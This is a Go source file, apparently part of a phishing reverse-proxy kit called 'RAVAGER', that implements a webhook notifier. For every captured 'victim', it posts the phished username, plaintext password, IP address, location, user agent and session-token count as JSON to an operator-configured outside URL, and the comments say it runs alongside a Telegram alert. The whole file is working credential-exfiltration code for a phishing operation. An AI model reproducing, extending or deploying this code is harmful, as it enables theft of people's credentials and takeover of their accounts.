// ── proxy/webhook.go ────────────────────────────────────────
package proxy

import (
	"bytes"
	"encoding/json"
	"fmt"
	"log"
	"net/http"
	"sync"
	"time"
)

// WebhookConfig is the phishlet's outbound notification hook. It fires once
// per victim epoch, alongside the Telegram alert, and carries the same data
// in a machine-readable shape.
type WebhookConfig struct {
	URL     string            `json:"url"`
	Method  string            `json:"method"`
	Headers map[string]string `json:"headers"`
	Secret  string            `json:"secret"`
	Timeout int               `json:"timeout"`
}

// webhookPayload is the JSON body posted to the hook.
type webhookPayload struct {
	Event     string            `json:"event"`
	VictimID  string            `json:"victim_id"`
	Username  string            `json:"username"`
	Password  string            `json:"password"`
	IP        string            `json:"ip"`
	Country   string            `json:"country"`
	City      string            `json:"city"`
	Phishlet  string            `json:"phishlet"`
	UserAgent string            `json:"user_agent"`
	Tokens    int               `json:"token_count"`
	Custom    map[string]string `json:"custom"`
	Timestamp time.Time         `json:"timestamp"`
}

// WebhookNotifier posts capture events. A nil notifier is a no-op.
type WebhookNotifier struct {
	cfg    WebhookConfig
	client *http.Client
	mu     sync.Mutex
	last   time.Time
}

func NewWebhookNotifier(cfg WebhookConfig) *WebhookNotifier {
	if cfg.URL == "" {
		return nil
	}
	if cfg.Method == "" {
		cfg.Method = http.MethodPost
	}
	timeout := time.Duration(cfg.Timeout) * time.Second
	if timeout <= 0 {
		timeout = 8 * time.Second
	}
	return &WebhookNotifier{cfg: cfg, client: &http.Client{Timeout: timeout}}
}

// Send fires the hook for one victim. Failures are logged, never fatal.
func (n *WebhookNotifier) Send(v *Victim) {
	if n == nil {
		return
	}
	payload := webhookPayload{
		Event:     "capture",
		VictimID:  v.ID,
		Username:  v.Username,
		Password:  v.Password,
		IP:        stripPort(v.IP),
		Country:   v.Country,
		City:      v.City,
		Phishlet:  v.Phishlet,
		UserAgent: v.UserAgent,
		Tokens:    len(v.Tokens),
		Custom:    v.Custom,
		Timestamp: time.Now().UTC(),
	}
	body, err := json.Marshal(payload)
	if err != nil {
		log.Printf("[Webhook] encode: %v", err)
		return
	}

	n.mu.Lock()
	n.last = time.Now()
	n.mu.Unlock()

	req, err := http.NewRequest(n.cfg.Method, n.cfg.URL, bytes.NewReader(body))
	if err != nil {
		log.Printf("[Webhook] build request: %v", err)
		return
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "RAVAGER")
	if n.cfg.Secret != "" {
		req.Header.Set("X-Ravager-Secret", n.cfg.Secret)
	}
	for k, val := range n.cfg.Headers {
		req.Header.Set(k, val)
	}

	resp, err := n.client.Do(req)
	if err != nil {
		log.Printf("[Webhook] post: %v", err)
		return
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 300 {
		log.Printf("[Webhook] status %d for victim %s", resp.StatusCode, v.ID)
	}
}

// LastFired reports when the hook last ran, for the dashboard.
func (n *WebhookNotifier) LastFired() time.Time {
	if n == nil {
		return time.Time{}
	}
	n.mu.Lock()
	defer n.mu.Unlock()
	return n.last
}

// String makes the notifier safe to log.
func (n *WebhookNotifier) String() string {
	if n == nil {
		return "disabled"
	}
	return fmt.Sprintf("%s %s", n.cfg.Method, n.cfg.URL)
}
